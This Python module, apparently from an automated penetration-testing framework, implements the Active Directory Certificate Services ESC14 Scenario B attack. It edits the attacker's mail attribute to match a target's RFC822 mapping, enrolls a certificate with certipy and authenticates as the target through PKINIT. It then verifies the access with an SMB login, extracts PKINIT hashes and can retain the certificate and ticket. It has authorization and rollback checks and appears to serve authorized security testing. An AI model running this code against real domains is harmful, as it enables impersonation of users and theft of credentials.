"""ESC14 Scenario B: existing RFC822 mapping plus a reversible victim mail edit.

The target's mapping is never changed. A weak mapping is usable only on a DC
that still accepts it; certificate issuance and exact target ticket use decide
the result. The current account's prior mail value is restored on every path.
"""
from __future__ import annotations

import json
import re
import tempfile
from pathlib import Path

from cryptography import x509
from cryptography.hazmat.primitives.serialization.pkcs12 import load_key_and_certificates
from cryptography.x509.oid import ExtendedKeyUsageOID, ObjectIdentifier

from .. import netresolve, proof, states
from ..recommend import ParamSpec, values
from ._reveal_common import pkinit_hashes
from .adcs_esc1 import _RE_AUTH_OK, _RE_CCACHE, _RE_REQ_ISSUED
from .adcs_esc14 import (ADCSESC14Executor, _account, _CACHE_LOGIN,
                        _MAX_PFX_BYTES, _SMARTCARD_LOGON)
from .base import StepRecord, redact_argv
from .forge_common import _shred


_RFC822 = re.compile(r"^X509:<RFC822>([^\s<>]+@[^\s<>]+)$", re.I)
_SID_EXTENSION = ObjectIdentifier("1.3.6.1.4.1.311.25.2")
_SID_URL = "tag:microsoft.com,2022-09-14:sid:"


def _email_certificate_matches(path: Path, email: str) -> bool:
    """Require a fresh client-auth PFX with only the selected weak identifier."""
    if not path.is_file() or path.is_symlink() or not 0 < path.stat().st_size <= _MAX_PFX_BYTES:
        return False
    try:
        key, cert, _ = load_key_and_certificates(path.read_bytes(), None)
        if key is None or cert is None:
            return False
        eku = cert.extensions.get_extension_for_class(x509.ExtendedKeyUsage).value
        if ExtendedKeyUsageOID.CLIENT_AUTH not in eku and _SMARTCARD_LOGON not in eku:
            return False
        san = cert.extensions.get_extension_for_class(x509.SubjectAlternativeName).value
        if any(isinstance(value, x509.OtherName) for value in san):
            return False
        if any(isinstance(value, x509.UniformResourceIdentifier)
               and value.value.casefold().startswith(_SID_URL) for value in san):
            return False
        emails = san.get_values_for_type(x509.RFC822Name)
        if len(emails) != 1 or emails[0].casefold() != email.casefold():
            return False
        try:
            cert.extensions.get_extension_for_oid(_SID_EXTENSION)
        except x509.ExtensionNotFound:
            return True
        return False
    except (ValueError, TypeError, x509.ExtensionNotFound):
        return False


class ADCSESC14EmailExecutor(ADCSESC14Executor):
    technique = "ADCS-ESC14-B"
    verified_recipe = True  # owned-lab CLI proof: default and retained, independently scored
    recipe_ref = (
        "existing X509:<RFC822> target mapping -> temporary victim mail edit "
        "-> client-auth certificate without SID/UPN -> target PKINIT and ticket login "
        "-> exact victim mail restore"
    )

    def param_specs(self, ctx, finding):
        e = finding.entity or {}
        return [
            ParamSpec("ca_host", "target_host", "Issuing CA host.",
                      e.get("ca_host") or finding.host or None, "Explicit CA endpoint."),
            ParamSpec("ca", "free", "Issuing CA name.", e.get("ca"), "No implicit CA selector."),
            ParamSpec("template", "free", "No-SID client-auth template with email SAN.",
                      e.get("template"), "The issued certificate is checked independently."),
            ParamSpec("target_account", "escalation_target", "User with an existing X509:<RFC822> mapping.",
                      e.get("target_account"), "The target mapping is read, never changed."),
            ParamSpec("mapping_email", "free", "Select an existing mapped email if several exist.",
                      e.get("mapping_email") or "", "One matching mapping is otherwise selected.",
                      required=False),
            ParamSpec("reauth_target", "target_host", "SMB host for target-ticket proof.",
                      e.get("reauth_target") or ctx.config.dc_ip, "Exact cache-backed login."),
        ]

    def steps_preview(self, ctx, finding, params):
        v = values(params)
        return [
            f"read existing RFC822 mapping on {v['target_account']} and current account mail",
            "temporarily set current account mail to selected mapped email; read back",
            f"certipy-ad req -ca {v['ca']} -template {v['template']} -target {v['ca_host']}",
            "require client-auth PFX with exact email SAN, no UPN SAN and no SID extension",
            f"certipy-ad auth as {v['target_account']}; cache-backed SMB on {v['reauth_target']}",
            "restore exact prior mail value and destroy temporary bearer files",
            ("privately retain proved PFX and ticket" if ctx.config.retain_access
             else "privately hand off target ticket only"),
        ]

    @staticmethod
    def _bloody(ctx, auth):
        user, _, flags = auth
        return ["bloodyAD", "-d", ctx.config.domain, "-u", user, *flags,
                "-H", ctx.config.dc_ip, "-i", ctx.config.dc_ip]

    def _read_object(self, ctx, auth, account, attrs, steps, label):
        argv = [*self._bloody(ctx, auth), "--json", "get", "object", "--attr",
                ",".join(attrs), account]
        res = ctx.runner.run(argv, timeout=ctx.config.tool_timeout_s)
        record = None
        if res.returncode == 0 and not res.error and not res.timed_out:
            try:
                rows = json.loads(res.stdout or "")
                if isinstance(rows, list) and len(rows) == 1 and isinstance(rows[0], dict):
                    item = rows[0]
                    if (isinstance(item.get("distinguishedName"), str)
                            and item["distinguishedName"]
                            and isinstance(item.get("sAMAccountName"), str)
                            and item["sAMAccountName"].casefold() == _account(account).casefold()):
                        record = item
            except (ValueError, TypeError):
                pass
        steps.append(StepRecord(label, record is not None, redact_argv(argv), res.returncode))
        return record

    def _read_mail(self, ctx, auth, account, steps, label):
        row = self._read_object(ctx, auth, account, ["sAMAccountName", "mail"], steps, label)
        if row is None:
            return False, None
        mail = row.get("mail")
        if mail is None or mail == []:
            return True, None
        if isinstance(mail, list) and len(mail) == 1:
            mail = mail[0]
        if isinstance(mail, str) and mail:
            return True, mail
        return False, None

    def _set_mail(self, ctx, auth, account, mail, steps, label):
        argv = [*self._bloody(ctx, auth), "set", "object", account, "mail"]
        if mail is not None:
            argv += ["-v", mail]
        res = ctx.runner.run(argv, timeout=ctx.config.tool_timeout_s)
        safe = ["<mapped email>" if i and argv[i - 1] == "-v" else arg
                for i, arg in enumerate(argv)]
        ok = res.returncode == 0 and not res.error and not res.timed_out
        steps.append(StepRecord(label, ok, redact_argv(safe), res.returncode))
        return ok

    def teardown(self, ctx, obligation, steps=None):
        steps = [] if steps is None else steps
        auth = self._auth(ctx)
        folder = Path(obligation["folder"])
        restored = False
        try:
            if auth is not None:
                readable, current = self._read_mail(ctx, auth, obligation["victim"], steps,
                                                    "read_esc14b_before_restore")
                baseline = obligation["baseline"]
                if readable and current == baseline:
                    restored = True
                elif readable and current == obligation["email"]:
                    wrote = self._set_mail(ctx, auth, obligation["victim"], baseline,
                                           steps, "restore_esc14b_mail")
                    readable, after = self._read_mail(ctx, auth, obligation["victim"],
                                                      steps, "verify_esc14b_mail")
                    restored = wrote and readable and after == baseline
        finally:
            _shred(folder)
        gone = not list(folder.glob("*.pfx")) and not list(folder.glob("*.ccache"))
        return {"performed": True, "verified": restored and gone,
                "method": "restore exact prior mail, read back, destroy PFX/cache"}

    def execute(self, ctx, finding, params):
        cfg, v = ctx.config, values(params)
        steps, errors = [], []
        gate = {"classifier": "not_required", "op": None}
        mutation = {"applied": False,
                    "rollback": {"performed": False, "verified": False, "method": None}}
        artifact = {"_reveal": [], "steps": [], "gate": gate, "mutation": mutation,
                    "terminal_fact": None, "complete": False, "errors": errors}
        ctx._pending_reveal_artifact = artifact

        def finish():
            artifact["steps"] = [step.as_step() for step in steps]
            return artifact

        auth = self._auth(ctx)
        if auth is None:
            errors.append("missing_enrollment_auth")
            return finish()
        if cfg.retain_access and ctx.composed:
            errors.append("retention_unsupported_in_composed_chain")
            return finish()
        target = v["target_account"]
        row = self._read_object(ctx, auth, target,
                                ["sAMAccountName", "objectClass", "altSecurityIdentities"],
                                steps, "read_esc14b_target_mapping")
        if row is None:
            errors.append("target_mapping_unreadable")
            return finish()
        classes = row.get("objectClass") or []
        if (not isinstance(classes, list)
                or "user" not in [str(x).casefold() for x in classes]
                or "computer" in [str(x).casefold() for x in classes]):
            errors.append("target_not_user")
            return finish()
        mappings = row.get("altSecurityIdentities") or []
        if not isinstance(mappings, list) or not all(isinstance(x, str) for x in mappings):
            errors.append("target_mapping_invalid")
            return finish()
        emails = [m[1] for value in mappings if (m := _RFC822.fullmatch(value))]
        selected = (v["mapping_email"] or "").strip()
        matches = [email for email in emails if email.casefold() == selected.casefold()] if selected else emails
        if len(matches) != 1:
            errors.append("rfc822_mapping_unavailable_or_ambiguous")
            return finish()
        email = matches[0]
        victim = auth[0]
        readable, baseline = self._read_mail(ctx, auth, victim, steps, "baseline_esc14b_mail")
        if not readable:
            errors.append("victim_mail_unreadable")
            return finish()
        if baseline is not None and baseline.casefold() == email.casefold():
            errors.append("victim_mail_already_matches")
            return finish()
        verdict = ctx.authorizer.authorize("esc14b_victim_mail_write",
                                           {"victim": victim, "target_account": target})
        if verdict == "denied":
            gate.update(classifier="denied", op="esc14b_victim_mail_write")
            errors.append("gate_denied:esc14b_victim_mail_write")
            return finish()
        if verdict == "approved":
            gate.update(classifier="approved", op="esc14b_victim_mail_write")

        Path(ctx.output_dir).mkdir(parents=True, exist_ok=True)
        with tempfile.TemporaryDirectory(prefix=".esc14b-", dir=ctx.output_dir) as scratch:
            folder = Path(scratch)
            pfx = folder / "enrolled.pfx"
            obligation = {"victim": victim, "baseline": baseline,
                          "email": email, "folder": scratch}
            ctx._pending_teardown = obligation
            edited = issued = authenticated = reauthed = False
            pfx_bytes = cache_bytes = None
            try:
                before_ok, before = self._read_mail(ctx, auth, victim, steps,
                                                     "recheck_esc14b_mail")
                if not before_ok or before != baseline:
                    errors.append("esc14b_baseline_changed")
                else:
                    wrote = self._set_mail(ctx, auth, victim, email, steps,
                                            "set_esc14b_mail")
                    mutation["applied"] = wrote
                    read_ok, current = self._read_mail(ctx, auth, victim, steps,
                                                       "verify_esc14b_mail_set")
                    edited = wrote and read_ok and current is not None and current.casefold() == email.casefold()
                    if not edited:
                        errors.append("esc14b_mail_unconfirmed")
                if edited:
                    user, certipy_auth, _ = auth
                    req_argv = ["certipy-ad", "req", "-u", f"{user}@{cfg.domain}",
                                *certipy_auth, "-dc-ip", cfg.dc_ip, "-ca", v["ca"],
                                "-template", v["template"], "-target", v["ca_host"],
                                "-out", pfx.name]
                    res = ctx.runner.run(req_argv, timeout=cfg.tool_timeout_s,
                                         cwd=scratch, env={"KRB5CCNAME": None})
                    issued = (res.returncode == 0 and not res.error and not res.timed_out
                              and bool(_RE_REQ_ISSUED.search((res.stdout or "") + (res.stderr or "")))
                              and _email_certificate_matches(pfx, email))
                    steps.append(StepRecord("enroll_esc14b_certificate", issued,
                                            redact_argv(req_argv), res.returncode))
                    if not issued:
                        errors.append("esc14b_certificate_unavailable")
                if issued:
                    auth_argv = ["certipy-ad", "auth", "-pfx", str(pfx),
                                 "-username", _account(target), "-domain", cfg.domain,
                                 "-dc-ip", cfg.dc_ip]
                    res = ctx.runner.run(auth_argv, timeout=cfg.tool_timeout_s,
                                         cwd=scratch, env={"KRB5CCNAME": None},
                                         input_data="Y\nY\n")
                    output = (res.stdout or "") + (res.stderr or "")
                    match = _RE_CCACHE.search(output)
                    cache = folder / Path(match[1]).name if match else None
                    principal = f"{_account(target)}@{cfg.domain}"
                    authenticated = (res.returncode == 0 and not res.error and not res.timed_out
                                     and bool(_RE_AUTH_OK.search(output)) and cache is not None
                                     and cache.is_file()
                                     and bool(re.search(r"Using principal:\s*['\"]?"
                                                        + re.escape(principal) + r"(?:['\"]|\s|$)",
                                                        output, re.I)))
                    steps.append(StepRecord("pkinit_as_mapped_target", authenticated,
                                            redact_argv(auth_argv), res.returncode))
                    if not authenticated:
                        errors.append("esc14b_pkinit_failed")
                if authenticated:
                    access_argv = ["nxc", "smb", v["reauth_target"], "--use-kcache",
                                   *netresolve.nxc_kerberos_flags(cfg)]
                    res = ctx.runner.run(access_argv, timeout=cfg.tool_timeout_s,
                                         cwd=scratch, env={"KRB5CCNAME": str(cache)})
                    identities = [_account(m[1]).casefold()
                                  for m in _CACHE_LOGIN.finditer(res.stdout or "")]
                    reauthed = (res.returncode == 0 and _account(target).casefold() in identities)
                    steps.append(StepRecord("target_ticket_login", reauthed,
                                            redact_argv(access_argv), res.returncode))
                    if not reauthed:
                        errors.append("esc14b_target_login_failed")
                    else:
                        artifact["_reveal"].extend(
                            pkinit_hashes(self.technique, target, output))
                        cache_bytes = cache.read_bytes()
                        if cfg.retain_access:
                            pfx_bytes = pfx.read_bytes()
            finally:
                mutation["rollback"] = self.teardown(ctx, obligation, steps)
                if mutation["rollback"]["verified"]:
                    ctx._pending_teardown = None
                else:
                    errors.append("esc14b_mail_restore_unverified")

            complete = edited and issued and authenticated and reauthed and mutation["rollback"]["verified"]
            if complete and cfg.retain_access:
                try:
                    self._retain_credentials(ctx, target, pfx_bytes, cache_bytes)
                except (ValueError, OSError, TypeError):
                    complete = False
                    errors.append("retention_persistence_failed")
                else:
                    mutation["retained"] = True
            if complete:
                artifact["_ccache_bytes"] = cache_bytes
            artifact["complete"] = complete
            artifact["terminal_fact"] = proof.build_terminal_fact(
                self.terminal_kind, ok=complete, impersonated=f"{_account(target)}@{cfg.domain}",
                predicate=("used a pre-existing RFC822 mapping, restored victim mail, "
                           "and authenticated as the target through a new certificate and ticket"
                           if complete else "ESC14-B target authentication or rollback not proved"),
                proof_token=proof.proof_token(self.technique, cfg.domain, target, v["ca"],
                                              "mapped_auth" if complete else "unconfirmed"),
                extra={"ca": v["ca"], "template": v["template"],
                       "target_account": target, "ca_host": v["ca_host"]},
            )
        return finish()
